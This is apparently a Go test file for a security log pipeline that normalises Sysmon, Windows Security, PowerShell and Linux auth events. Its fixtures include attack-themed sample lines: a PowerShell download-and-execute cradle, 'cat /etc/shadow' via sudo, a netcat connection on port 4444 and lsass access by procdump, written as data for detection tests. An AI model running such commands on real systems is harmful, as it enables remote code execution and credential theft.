	msg := "Process Create:\r\nImage: C:\\Users\\bob\\evil.exe\r\nCommandLine: evil.exe\r\nUser: CORP\\bob\r\nHashes: SHA1=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA,MD5=BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB,SHA256=CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC,IMPHASH=DD"
	b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": 1, "Message": msg})
	ev := Normalize("win.sysmon", decode(t, string(b)), now)
	expect(t, ev.Document(), map[string]any{
		"process_md5": strings.Repeat("b", 32), "process_sha1": strings.Repeat("a", 40), "process_sha256": strings.Repeat("c", 64),
	})
}

// Sysmon's file blocks are file events; its configuration changing stays in
// Other.
func TestSysmonFileBlocks(t *testing.T) {
	msg := "File Block Executable:\r\nImage: C:\\Windows\\System32\\curl.exe\r\nTargetFilename: C:\\Users\\bob\\x.exe\r\nUser: CORP\\bob"
	b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": 27, "Message": msg})
	expect(t, Normalize("win.sysmon", decode(t, string(b)), now).Document(), map[string]any{
		"datamodel": "Filesystem", "action": "blocked", "signature": "Executable file creation blocked",
		"file_path": `C:\Users\bob\x.exe`, "file_name": "x.exe", "process_path": `C:\Windows\System32\curl.exe`,
	})
	b, _ = json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": 16, "Message": "Sysmon config state changed:"})
	expect(t, Normalize("win.sysmon", decode(t, string(b)), now).Document(), map[string]any{
		"datamodel": "Other", "signature": "Sysmon configuration changed",
	})
}

// A command line spanning several lines in the rendered message stays whole,
// blank lines included, and the fields after it are still read. (A line
// shaped like "Key: value" ends it: the rendered message cannot tell them
// apart, which is why the OTLP path reads the named values instead.)
func TestSysmonMultiLineCommandLine(t *testing.T) {
	msg := "Process Create:\r\nImage: C:\\Windows\\System32\\cmd.exe\r\nOriginalFileName: Cmd.Exe\r\n" +
		"CommandLine: cmd /c echo one\r\necho two\r\n\r\necho three\r\nCurrentDirectory: C:\\Temp\\\r\n" +
		"User: CORP\\bob\r\nLogonId: 0x3E7\r\nIntegrityLevel: High\r\nParentProcessId: 77\r\nParentUser: CORP\\svc"
	b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": 1, "Message": msg})
	ev := Normalize("win.sysmon", decode(t, string(b)), now)
	expect(t, ev.Document(), map[string]any{
		"process": "cmd /c echo one\necho two\n\necho three", "original_file_name": "Cmd.Exe",
		"process_current_directory": `C:\Temp\`, "logon_id": "0x3E7", "process_integrity_level": "High",
		"parent_process_id": int64(77), "parent_user": `CORP\svc`,
	})
}

func TestSysmonNetwork(t *testing.T) {
	msg := "Network connection detected:\r\nRuleName: -\r\nProcessId: 6120\r\nImage: C:\\Tools\\nc.exe\r\nUser: CORP\\bob\r\nProtocol: tcp\r\nSourceIsIpv6: False\r\nSourceIp: 10.0.0.5\r\nSourcePort: 50000\r\nDestinationIp: 198.51.100.7\r\nDestinationHostname: -\r\nDestinationPort: 4444\r\nDestinationPortName: -"
	b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": 3,
		"ProviderName": "Microsoft-Windows-Sysmon", "Message": msg})
	ev := Normalize("win.sysmon", decode(t, string(b)), now)
	doc := ev.Document()
	expect(t, doc, map[string]any{
		"datamodel": "Network_Traffic", "dest": "198.51.100.7", "dest_port": int64(4444), "process_name": "nc.exe", "transport": "tcp",
		"src_is_ipv6": "false", "provider": "Microsoft-Windows-Sysmon", "process_id": int64(6120),
	})
	if _, ok := doc["dest_port_name"]; ok {
		t.Errorf("dest_port_name '-' should be dropped")
	}
	if _, ok := doc["dest_host"]; ok {
		t.Errorf("dest_host '-' should be dropped")
	}
}

func TestLinuxAuthLines(t *testing.T) {
	cases := []struct {
		line string
		want map[string]any
	}{
		{"Oct 11 09:15:02 web1 sshd[811]: Failed password for invalid user oracle from 192.0.2.4 port 40122 ssh2",
			map[string]any{"datamodel": "Authentication", "action": "failure", "user": "oracle", "src": "192.0.2.4", "reason": "unknown user", "host": "web1", "app": "sshd", "process_id": int64(811)}},
		{"Oct 11 09:15:09 web1 sshd[812]: Accepted publickey for deploy from 192.0.2.10 port 40200 ssh2: RSA SHA256:abc",
			map[string]any{"action": "success", "user": "deploy", "authentication_method": "publickey"}},
		// OpenSSH 9.8 and later (Debian 13, Ubuntu 24.10, Fedora 41, RHEL 10).
		{"Oct 11 09:15:20 web1 sshd-session[1234]: Accepted password for root from 192.0.2.11 port 50000 ssh2",
			map[string]any{"datamodel": "Authentication", "action": "success", "user": "root", "src": "192.0.2.11", "app": "sshd", "process_id": int64(1234)}},
		{"Oct 11 09:15:21 web1 sshd-auth[1235]: Failed password for bob from 192.0.2.11 port 50001 ssh2",
			map[string]any{"datamodel": "Authentication", "action": "failure", "user": "bob", "app": "sshd"}},
		{"Oct 11 09:16:00 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
			map[string]any{"datamodel": "Authentication", "action": "success", "src_user": "alice", "user": "root", "process": "/usr/bin/cat /etc/shadow"}},
		{"Oct 11 09:16:30 web1 sudo:    alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash",
			map[string]any{"action": "failure", "reason": "bad password"}},
		// Without a terminal sudo leaves TTY out.
		{"Oct 11 09:16:40 web1 sudo: e2e-tester : PWD=/home/e2e tester ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
			map[string]any{"datamodel": "Authentication", "action": "success", "src_user": "e2e-tester", "user": "root", "process": "/usr/bin/cat /etc/shadow"}},
		{"Oct 11 09:16:45 web1 sudo: e2e-tester : 3 incorrect password attempts ; PWD=/home/e2e-tester ; USER=root ; COMMAND=/usr/bin/true",
			map[string]any{"action": "failure", "reason": "bad password", "src_user": "e2e-tester"}},
		{"Oct 11 09:16:47 web1 sudo: e2e-tester : user NOT in sudoers ; PWD=/root ; USER=root ; COMMAND=/usr/bin/true",
			map[string]any{"datamodel": "Authentication", "action": "failure", "reason": "user NOT in sudoers", "signature": "sudo refused", "src_user": "e2e-tester", "user": "root", "process": "/usr/bin/true"}},
		// A command whose arguments look like more fields is read whole.
		{"Oct 11 09:16:48 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash -c id ; A=b ; COMMAND=/usr/bin/true",
			map[string]any{"action": "success", "process": "/bin/bash -c id ; A=b ; COMMAND=/usr/bin/true"}},
		{"Oct 11 09:16:50 web1 sudo:    alice : TTY=pts/1 ; PWD=/srv ; USER=root ; GROUP=adm ; COMMAND=/bin/ls",
			map[string]any{"action": "success", "process": "/bin/ls"}},
		{"Oct 11 09:17:00 web1 useradd[900]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash",
			map[string]any{"datamodel": "Change", "action": "created", "object": "backdoor"}},
		{"Oct 11 09:18:00 web1 su[901]: pam_unix(su:session): session opened for user root(uid=0) by alice(uid=1000)",
			map[string]any{"datamodel": "Authentication", "action": "success", "user": "root", "src_user": "alice", "app": "su"}},
		{"Oct 11 09:19:00 web1 cron[5]: (root) CMD (run-parts /etc/cron.hourly)",
			map[string]any{"datamodel": "Other", "app": "cron", "sourcetype": "linux:auth"}},
	}
	for _, c := range cases {
		ev := Normalize("linux.auth", map[string]any{"log": c.line}, now)
		doc := ev.Document()
		expect(t, doc, c.want)
		if doc["message"] != c.line {
			t.Errorf("message not preserved for %q", c.line)
		}
		if !strings.HasPrefix(doc["@timestamp"].(string), "2026-10-11T") {
			t.Errorf("timestamp = %v", doc["@timestamp"])
		}
	}
}

func TestJournal(t *testing.T) {
	r := map[string]any{
		"_HOSTNAME": "db1", "SYSLOG_IDENTIFIER": "sshd", "_PID": "77",
		"MESSAGE":              "Failed password for root from 198.51.100.2 port 2222 ssh2",
		"__REALTIME_TIMESTAMP": "1791763200000000",
	}
	doc := Normalize("linux.journal", r, now).Document()
	expect(t, doc, map[string]any{"user": "root", "action": "failure", "host": "db1", "@timestamp": "2026-10-12T00:00:00Z"})
}

func TestUnknownRecordStaysSearchable(t *testing.T) {
	r := decode(t, `{"date": 1791720000.5, "level": "warn", "detail": {"a": 1}}`)
	doc := Normalize("app.custom", r, now).Document()
	expect(t, doc, map[string]any{"datamodel": "Other", "level": "warn", "detail": `{"a":1}`, "@timestamp": "2026-10-11T12:00:00.5Z"})
	if doc["message"] == nil {
		t.Error("message missing")
	}
}

type fakeBulk struct{ docs []store.IndexedDoc }

func (f *fakeBulk) Bulk(_ context.Context, docs []store.IndexedDoc) ([]store.BulkItemError, error) {
	f.docs = append(f.docs, docs...)
	return nil, nil
}

func TestPipelineRoutesToDailyModelIndex(t *testing.T) {
	fb := &fakeBulk{}
	p := &Pipeline{Store: fb, Prefix: "sig", Now: func() time.Time { return now }}
	res, err := p.Ingest(context.Background(), "linux.auth", []map[string]any{
		{"log": "Oct 11 09:15:02 web1 sshd[811]: Failed password for bob from 192.0.2.4 port 1 ssh2"},
		{"log": "not syslog at all"},
	})
	if err != nil || res.Indexed != 2 {
		t.Fatalf("res=%+v err=%v", res, err)
	}
	if fb.docs[0].Index != "sig-authentication-2026.10.11" || fb.docs[1].Index != "sig-other-2026.10.11" {
		t.Errorf("indexes = %s, %s", fb.docs[0].Index, fb.docs[1].Index)
	}
	if s := p.Stats(); s.Received != 2 || s.Indexed != 2 {
		t.Errorf("stats = %+v", s)
	}
}

func TestIngestEvents(t *testing.T) {
	fb := &fakeBulk{}
	p := &Pipeline{Store: fb, Prefix: "sig", Now: func() time.Time { return now }}
	auth := ParseProgram("web1", "sshd", "7", "Failed password for root from 192.0.2.4 port 22 ssh2", "syslog")
	auth.Time = time.Date(2026, 10, 10, 23, 0, 0, 0, time.UTC)
	res, err := p.IngestEvents(context.Background(), []Event{auth, {Fields: map[string]any{"message": "no time, no model"}}})
	if err != nil || res.Indexed != 2 {
		t.Fatalf("res=%+v err=%v", res, err)
	}
	if fb.docs[0].Index != "sig-authentication-2026.10.10" || fb.docs[1].Index != "sig-other-2026.10.11" {
		t.Errorf("indexes = %s, %s", fb.docs[0].Index, fb.docs[1].Index)
	}
	expect(t, fb.docs[1].Doc, map[string]any{"datamodel": "Other", "@timestamp": "2026-10-11T12:00:00Z"})
	if s := p.Stats(); s.Received != 2 || s.Indexed != 2 {
		t.Errorf("stats = %+v", s)
	}
}

func TestGuessYear(t *testing.T) {
	cases := []struct{ stamp, now, want string }{
		{"Oct 11 09:15:02", "2026-10-11T12:00:00Z", "2026-10-11T09:15:02Z"},
		{"Oct 12 11:00:00", "2026-10-11T12:00:00Z", "2026-10-12T11:00:00Z"}, // within a day ahead: clock skew
		{"Dec 31 23:59:59", "2027-01-01T00:00:30Z", "2026-12-31T23:59:59Z"},
	}
	for _, c := range cases {
		st, _ := time.Parse("Jan _2 15:04:05", c.stamp)
		n, _ := time.Parse(time.RFC3339, c.now)
		if got := GuessYear(st, n).Format(time.RFC3339); got != c.want {
			t.Errorf("%s at %s = %s, want %s", c.stamp, c.now, got, c.want)
		}
	}
}

func TestSysmonEventTypes(t *testing.T) {
	sysmon := func(id int, lines ...string) map[string]any {
		b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "WS1", "EventID": id,
			"Message": strings.Join(lines, "\r\n")})
		return Normalize("win.sysmon", decode(t, string(b)), now).Document()
	}
	expect(t, sysmon(7, "Image loaded:", `Image: C:\Users\bob\app.exe`, "ProcessId: 4242", `ImageLoaded: C:\Users\bob\evil.dll`,
		"Description: Evil", "OriginalFileName: evil.dll", "Hashes: SHA256=ABCD,IMPHASH=EF01", "Signed: false", "Signature: -",
		"SignatureStatus: Unavailable", `User: CORP\bob`), map[string]any{
		"datamodel": "Image_Load", "process_name": "app.exe", "loaded_file_path": `C:\Users\bob\evil.dll`, "loaded_file_name": "evil.dll",
		"signed": "false", "signature_status": "Unavailable", "process_id": int64(4242), "user": `CORP\bob`,
		"loaded_file_description": "Evil", "loaded_original_file_name": "evil.dll", "loaded_file_hash": "SHA256=ABCD,IMPHASH=EF01",
	})
	expect(t, sysmon(10, "Process accessed:", `SourceImage: C:\Tools\procdump.exe`, "SourceProcessId: 77", `TargetImage: C:\Windows\system32\lsass.exe`,
		"TargetProcessId: 640", "GrantedAccess: 0x1410", `CallTrace: C:\Windows\SYSTEM32\ntdll.dll+9d4c4|UNKNOWN(00007FFB)`, `SourceUser: CORP\bob`), map[string]any{
		"datamodel": "Endpoint", "signature": "Process accessed", "process_name": "procdump.exe", "target_process_name": "lsass.exe",
		"target_process_id": int64(640), "granted_access": "0x1410", "call_trace": `C:\Windows\SYSTEM32\ntdll.dll+9d4c4|UNKNOWN(00007FFB)`,
	})
	expect(t, sysmon(8, "CreateRemoteThread detected:", `SourceImage: C:\Tools\inject.exe`, `TargetImage: C:\Windows\explorer.exe`,
		"StartAddress: 0x00000000025D0000", "StartModule: -", "StartFunction: -"), map[string]any{
		"datamodel": "Endpoint", "signature": "Remote thread created", "target_process_path": `C:\Windows\explorer.exe`, "start_address": "0x00000000025D0000",
	})
	expect(t, sysmon(11, "File created:", `Image: C:\Windows\System32\cmd.exe`, `TargetFilename: C:\Users\bob\AppData\Roaming\run.vbs`), map[string]any{
		"datamodel": "Filesystem", "action": "created", "file_name": "run.vbs", "process_name": "cmd.exe",
	})
	expect(t, sysmon(23, "File Delete archived:", `Image: C:\x.exe`, `TargetFilename: C:\logs\a.log`, "Hashes: SHA256=ABCD"), map[string]any{
		"datamodel": "Filesystem", "action": "deleted", "file_path": `C:\logs\a.log`, "file_hash": "abcd",
	})
	expect(t, sysmon(13, "Registry value set:", "EventType: SetValue", `Image: C:\x.exe`,
		`TargetObject: HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\Updater`, `Details: C:\Users\bob\u.exe`), map[string]any{
		"datamodel": "Registry", "action": "modified", "registry_value_name": "Updater", "registry_key_name": "Run",
		"registry_value_data": `C:\Users\bob\u.exe`, "registry_event_type": "SetValue",
	})
	expect(t, sysmon(12, "Registry object added or deleted:", "EventType: CreateKey", `TargetObject: HKLM\System\CurrentControlSet\Services\Evil`), map[string]any{
		"datamodel": "Registry", "action": "created", "registry_key_name": "Evil",
	})
	expect(t, sysmon(5, "Process terminated:", `Image: C:\Windows\System32\vssadmin.exe`, "ProcessId: 4242", `User: CORP\bob`), map[string]any{
		"datamodel": "Endpoint", "action": "stopped", "signature_id": "5", "process_name": "vssadmin.exe", "process_id": int64(4242),
	})
	expect(t, sysmon(9, "RawAccessRead detected:", `Image: C:\Tools\dd.exe`, `Device: \Device\Harddisk0\DR0`), map[string]any{
		"datamodel": "Endpoint", "signature": "RawAccessRead detected", "device": `\Device\Harddisk0\DR0`, "process_name": "dd.exe",
	})
	expect(t, sysmon(15, "File stream created:", `Image: C:\Program Files\Mozilla Firefox\firefox.exe`,
		`TargetFilename: C:\Users\bob\Downloads\setup.exe:Zone.Identifier`, "Hash: SHA256=ABCD,IMPHASH=00",
		`Contents: [ZoneTransfer]  ZoneId=3`), map[string]any{
		"datamodel": "Filesystem", "action": "created", "signature": "File stream created", "file_name": "setup.exe:Zone.Identifier",
		"file_hash": "abcd", "file_hashes": "SHA256=ABCD,IMPHASH=00", "file_contents": "[ZoneTransfer]  ZoneId=3", "process_name": "firefox.exe",
	})
	expect(t, sysmon(17, "Pipe Created:", "EventType: CreatePipe", `PipeName: \MSSE-1234-server`, `Image: C:\Users\bob\beacon.exe`), map[string]any{
		"datamodel": "Endpoint", "signature": "Pipe Created", "pipe_name": `\MSSE-1234-server`, "pipe_event_type": "CreatePipe", "process_name": "beacon.exe",
	})
	expect(t, sysmon(18, "Pipe Connected:", "EventType: ConnectPipe", `PipeName: \lsarpc`, `Image: C:\x.exe`), map[string]any{
		"datamodel": "Endpoint", "signature": "Pipe Connected", "pipe_name": `\lsarpc`, "pipe_event_type": "ConnectPipe",
	})
	expect(t, sysmon(22, "Dns query:", `Image: C:\x.exe`, "QueryName: bad.example", "QueryStatus: 9003", "QueryResults: -"), map[string]any{
		"datamodel": "Network_Resolution", "query": "bad.example", "reply_code": "NXDomain", "process_name": "x.exe",
	})

	b, _ := json.Marshal(map[string]any{"Channel": "Microsoft-Windows-PowerShell/Operational", "Computer": "WS1", "EventID": "4104",
		"StringInserts": []string{"2", "3", "IEX (New-Object Net.WebClient).DownloadString('http://x')", "{5d1b4c2e-0d3a-4b8e-9c71-2a5d8e4f9b10}", ""}})
	expect(t, Normalize("win.powershell", decode(t, string(b)), now).Document(), map[string]any{
		"datamodel": "Script", "script_block_text": "IEX (New-Object Net.WebClient).DownloadString('http://x')",
		"script_block_id": "5d1b4c2e-0d3a-4b8e-9c71-2a5d8e4f9b10", "script_part": int64(2), "script_parts": int64(3),
	})
}

func TestWindowsSecurityNamedEvents(t *testing.T) {
	security := func(id string, data map[string]string) map[string]any {
		return Normalize("win.events", WinEventRecord("Security", id, "DC1", now, data), now).Document()
	}
	subject := func(m map[string]string) map[string]string {
		m["SubjectUserSid"], m["SubjectUserName"], m["SubjectDomainName"], m["SubjectLogonId"] = "S-1-5-21-1-1104", "eve", "CORP", "0x1a2b"
		return m
	}
	expect(t, security("4776", map[string]string{"PackageName": "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0", "TargetUserName": "bob",
		"Workstation": "RULER", "Status": "0xc0000064"}), map[string]any{
		"datamodel": "Authentication", "action": "failure", "user": "bob", "src_host": "RULER", "ntlm_status": "0xc0000064",
		"authentication_method": "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0",
	})
	expect(t, security("4771", map[string]string{"TargetUserName": "bob", "TargetSid": "S-1-5-21-1-1105", "ServiceName": "krbtgt/CORP",
		"TicketOptions": "0x40810010", "Status": "0x18", "PreAuthType": "2", "IpAddress": "::ffff:192.0.2.10", "IpPort": "50123"}), map[string]any{
		"datamodel": "Authentication", "action": "failure", "user": "bob", "kerberos_status": "0x18", "src": "192.0.2.10", "src_port": int64(50123),
	})
	expect(t, security("4741", subject(map[string]string{"TargetUserName": "EVIL$", "TargetDomainName": "CORP", "TargetSid": "S-1-5-21-1-3001",
		"SamAccountName": "EVIL$", "NewUacValue": "0x80", "UserAccountControl": "\r\n\t\t%%2087", "DnsHostName": "evil.corp.example.com",
		"ServicePrincipalNames": "HOST/evil.corp.example.com\r\n\t\tRestrictedKrbHost/EVIL"})), map[string]any{
		"datamodel": "Change", "action": "created", "object_category": "computer", "object": "EVIL$", "user": "eve", "user_sid": "S-1-5-21-1-1104",
		"new_uac_value": "0x80", "user_account_control": "%%2087", "dns_host_name": "evil.corp.example.com",
		"service_principal_names": "HOST/evil.corp.example.com RestrictedKrbHost/EVIL",
	})
	expect(t, security("4742", subject(map[string]string{"ComputerAccountChange": "-", "TargetUserName": "WS2$",
		"ServicePrincipalNames": "GC/dc2.corp.example.com/corp.example.com"})), map[string]any{
		"action": "modified", "object": "WS2$", "service_principal_names": "GC/dc2.corp.example.com/corp.example.com",
	})
	expect(t, security("4781", subject(map[string]string{"OldTargetUserName": "Administrator", "NewTargetUserName": "admin2",
		"TargetDomainName": "CORP", "TargetSid": "S-1-5-21-1-500"})), map[string]any{
		"datamodel": "Change", "object": "admin2", "old_object": "Administrator", "object_sid": "S-1-5-21-1-500", "user": "eve",
	})
	expect(t, security("4727", subject(map[string]string{"TargetUserName": "ESX Admins", "TargetDomainName": "CORP", "SamAccountName": "ESX Admins"})),
		map[string]any{"action": "created", "object_category": "group", "object": "ESX Admins", "sam_account_name": "ESX Admins"})
	expect(t, security("4730", subject(map[string]string{"TargetUserName": "Old Group"})), map[string]any{"action": "deleted", "object": "Old Group"})
	expect(t, security("4731", subject(map[string]string{"TargetUserName": "Backup Operators", "TargetDomainName": "WS1",
		"TargetSid": "S-1-5-21-2-1009", "PrivilegeList": "-", "SamAccountName": "Backup Operators", "SidHistory": "-"})), map[string]any{
		"datamodel": "Change", "action": "created", "object_category": "group", "object": "Backup Operators", "object_domain": "WS1",
		"object_sid": "S-1-5-21-2-1009", "user": "eve", "signature": "A security-enabled local group was created",
	})
	for id, sig := range map[string]string{
		"4744": "A security-disabled local group was created", "4749": "A security-disabled global group was created",
		"4754": "A security-enabled universal group was created", "4759": "A security-disabled universal group was created",
		"4783": "A basic application group was created", "4790": "An LDAP query group was created",
	} {
		expect(t, security(id, subject(map[string]string{"TargetUserName": "DnsAdmins"})),
			map[string]any{"datamodel": "Change", "action": "created", "object": "DnsAdmins", "user": "eve", "signature": sig})
	}
	expect(t, security("4729", subject(map[string]string{"MemberSid": "S-1-5-21-1-1105", "TargetUserName": "Domain Admins"})),
		map[string]any{"action": "modified", "member_sid": "S-1-5-21-1-1105", "object": "Domain Admins"})
	expect(t, security("4798", subject(map[string]string{"TargetUserName": "bob", "CallerProcessId": "0x1a4",
		"CallerProcessName": `C:\Users\eve\AppData\Roaming\Telegram Desktop\Telegram.exe`})), map[string]any{
		"action": "read", "object": "bob", "process_name": "Telegram.exe", "process_id": int64(420),
	})
	expect(t, security("4887", map[string]string{"RequestId": "57", "Requester": `CORP\eve`,
		"Attributes": "CertificateTemplate:ESC1\nSAN:upn=administrator@corp.example.com", "Disposition": "3", "Subject": "CN=eve"}), map[string]any{
		"action": "created", "object_category": "certificate", "cert_request_id": "57", "cert_requester": `CORP\eve`,
		"cert_attributes": "CertificateTemplate:ESC1\nSAN:upn=administrator@corp.example.com", "cert_subject": "CN=eve",
	})
	expect(t, security("1102", subject(map[string]string{})), map[string]any{"action": "deleted", "object_category": "audit_log", "user": "eve"})
	expect(t, security("4702", subject(map[string]string{"TaskName": `\Updater`,
		"TaskContentNew": `<Task><Actions><Exec><Command>cmd.exe</Command><Arguments>/c whoami</Arguments></Exec></Actions></Task>`})), map[string]any{
		"action": "modified", "task_name": `\Updater`, "task_command": "cmd.exe", "task_arguments": "/c whoami",
	})
	expect(t, security("4724", subject(map[string]string{"TargetUserName": "Administrator", "TargetDomainName": "CORP",
		"TargetSid": "S-1-5-21-1-500"})), map[string]any{
		"datamodel": "Change", "action": "modified", "object_category": "user", "object": "Administrator",
		"object_sid": "S-1-5-21-1-500", "user": "eve", "user_sid": "S-1-5-21-1-1104",
		"signature": "An attempt was made to reset an account's password",
	})
	expect(t, security("4723", subject(map[string]string{"TargetUserName": "bob", "TargetSid": "S-1-5-21-1-1105", "PrivilegeList": "-"})),
		map[string]any{"datamodel": "Change", "action": "modified", "object": "bob", "user": "eve"})
	expect(t, security("4725", subject(map[string]string{"TargetUserName": "bob", "TargetDomainName": "CORP"})),
		map[string]any{"datamodel": "Change", "signature": "A user account was disabled", "object": "bob", "object_domain": "CORP"})
	expect(t, security("4722", subject(map[string]string{"TargetUserName": "Guest"})),
		map[string]any{"datamodel": "Change", "signature": "A user account was enabled", "object": "Guest", "user": "eve"})
	expect(t, security("5140", subject(map[string]string{"ObjectType": "File", "IpAddress": "192.0.2.10", "IpPort": "50123",
		"ShareName": `\\*\ADMIN$`, "ShareLocalPath": `\??\C:\Windows`, "AccessMask": "0x1", "AccessList": "%%4416"})), map[string]any{
		"datamodel": "Filesystem", "share_name": `\\*\ADMIN$`, "share_path": `\??\C:\Windows`, "src": "192.0.2.10", "user": "eve",
	})
}

// TestSysmonLongMultiLineValueIsLinear: a command line continued over
// many lines used to be added to line by line, copying it each time, so a
// 1 MB record took minutes.
func TestSysmonLongMultiLineValueIsLinear(t *testing.T) {
	lines := strings.Repeat("x\r\n", 1<<18)
	msg := "Process Create:\r\nImage: C:\\a.exe\r\nCommandLine: a.exe\r\n" + lines + "User: CORP\\bob"
	start := time.Now()
	kv := keyValues(msg)
	if took := time.Since(start); took > 3*time.Second {
		t.Fatalf("took %v", took)
	}
	if want := "a.exe" + strings.Repeat("\nx", 1<<18); kv["CommandLine"] != want || kv["User"] != `CORP\bob` {
		t.Fatalf("CommandLine is %d bytes, User %q", len(kv["CommandLine"]), kv["User"])
	}
}

// TestMitigationsUserModeEvents checks that exploit protection blocks from
// the user mode log are read as the kernel mode log's are (BUY-05).
func TestMitigationsUserModeEvents(t *testing.T) {
	ev := otlpWindows(map[string]any{"channel": MitigationsUserChannel, "computer": "WS1", "event_id": map[string]any{"id": "12"},
		"provider": map[string]any{"name": "Microsoft-Windows-Security-Mitigations"}, "event_data": map[string]any{
			"ProcessPath": `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe`, "ImageName": `\Users\Public\evil.dll`}})
	if ev.Fields["sourcetype"] != "WinEventLog:"+MitigationsUserChannel ||
		ev.Fields["mitigation_process_path"] != `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe` ||
		ev.Fields["mitigation_image_name"] != `\Users\Public\evil.dll` {
		t.Errorf("user mode block = %v", ev.Fields)
	}
}

// slowBulk takes took of the clock at each write.
type slowBulk struct {
	fakeBulk
	clock *time.Time
	took  time.Duration
}

func (f *slowBulk) Bulk(ctx context.Context, docs []store.IndexedDoc) ([]store.BulkItemError, error) {
	*f.clock = f.clock.Add(f.took)
	return f.fakeBulk.Bulk(ctx, docs)
}

// After a slow write, every event written for a while says when it was
// written, so the detections still find one stored after the run whose
// window it falls in (re-check 5d).
func TestSlowWritesStampEveryEvent(t *testing.T) {
	clock := time.Now().UTC()
	fb := &slowBulk{clock: &clock, took: 20 * time.Second}
	p := &Pipeline{Store: fb, Prefix: "sig", Now: func() time.Time { return clock }}
	write := func() map[string]any {
		t.Helper()
		ev := Event{Time: clock, Model: "Other", Fields: map[string]any{"message": "x"}}
		if res, err := p.IngestEvents(context.Background(), []Event{ev}); err != nil || res.Indexed != 1 {
			t.Fatalf("%+v %v", res, err)
		}
		return fb.docs[len(fb.docs)-1].Doc
	}
	if d := write(); d[StoredField] != nil {
		t.Errorf("an on-time event before any slow write is stamped: %v", d[StoredField])
	}
	fb.took = 0
	at := clock
	if d := write(); d[StoredField] != FormatStored(at) {
		t.Errorf("after a slow write: stored %v, want %s", d[StoredField], FormatStored(at))
	}
	clock = clock.Add(slowFor + time.Second)
	if d := write(); d[StoredField] != nil {
		t.Errorf("long after the slow write: stored %v", d[StoredField])
	}
}

// recDoer records the requests a pipeline sends with Do.
type recDoer struct {
	mu   sync.Mutex
	reqs []string
	done chan struct{}
}

func (r *recDoer) Do(_ context.Context, method, path string, body any, _ any) error {
	b, _ := json.Marshal(body)
	r.mu.Lock()
	r.reqs = append(r.reqs, method+" "+path+" "+string(b))
	r.mu.Unlock()
	r.done <- struct{}{}
	return nil
}

// The events a slow write stored without StoredField are stamped once it
// ends, so one searchable only after its detections ran is found late
// (round 2 re-check, 4).
func TestSlowWriteStampsWhatItStored(t *testing.T) {
	clock := time.Now().UTC()
	fb := &slowBulk{clock: &clock, took: 40 * time.Second}
	rd := &recDoer{done: make(chan struct{}, 4)}
	p := &Pipeline{Store: fb, ByQuery: rd, Prefix: "sig", Now: func() time.Time { return clock }}
	at := clock
	ev := Event{Time: at, Model: "Other", Fields: map[string]any{"message": "x"}}
	if res, err := p.IngestEvents(context.Background(), []Event{ev}); err != nil || res.Indexed != 1 {
		t.Fatalf("%+v %v", res, err)
	}
	select {
	case <-rd.done:
	case <-time.After(5 * time.Second):
		t.Fatal("no stamp was sent")
	}
	rd.mu.Lock()
	defer rd.mu.Unlock()
	req := rd.reqs[0]
	idx := fb.docs[0].Index
	for _, want := range []string{"POST /" + idx + "/_update_by_query?conflicts=proceed", `"must_not":[{"exists":{"field":"` + StoredField + `"}}]`,
		`"at":"` + FormatStored(at.Add(40*time.Second)) + `"`, `"gte":"` + at.Format(time.RFC3339Nano) + `"`} {
		if !strings.Contains(req, want) {
			t.Errorf("stamp %s lacks %s", req, want)
		}
	}
	// A quick write sends none.
	fb.took = 0
	clock = clock.Add(slowFor + time.Minute)
	if _, err := p.IngestEvents(context.Background(), []Event{{Time: clock, Model: "Other", Fields: map[string]any{"message": "y"}}}); err != nil {
		t.Fatal(err)
	}
	select {
	case <-rd.done:
		t.Error("a quick write stamped")
	case <-time.After(200 * time.Millisecond):
	}
}

// A stamp names the batch's events by ID when they have one, and is
// otherwise kept to the batch's senders and twice its size; it runs
// throttled (round 3 re-check, 3).
func TestStampKeepsToTheBatch(t *testing.T) {
	at := time.Date(2026, 3, 1, 10, 0, 0, 0, time.UTC)
	ided := &stampSet{from: at, to: at, n: 2, ids: []string{"a", "b"}, senders: map[string]bool{}}
	b, _ := json.Marshal(stampBody(ided, 4, at))
	if !strings.Contains(string(b), `"ids":{"values":["a","b"]}`) || strings.Contains(string(b), `"range"`) || !strings.Contains(string(b), `"max_docs":4`) {
		t.Errorf("by ID: %s", b)
	}
	ranged := &stampSet{from: at, to: at.Add(time.Second), n: 3, noID: true, senders: map[string]bool{TokenIDField + "=t1": true, SenderField + "=10.0.0.1": true}}
	b, _ = json.Marshal(stampBody(ranged, 6, at))
	for _, want := range []string{`"range"`, `{"terms":{"` + TokenIDField + `":["t1"]}}`, `{"terms":{"` + SenderField + `":["10.0.0.1"]}}`, `"max_docs":6`} {
		if !strings.Contains(string(b), want) {
			t.Errorf("by range lacks %s: %s", want, b)
		}
	}
}

// A stamp waits out a pause instead of being dropped, and one that
// fails is kept, with what comes meanwhile, for after the pause (round 3
// security review, B1).
func TestStampsWaitOutAPause(t *testing.T) {
	clock := time.Now().UTC()
	fb := &slowBulk{clock: &clock, took: 40 * time.Second}
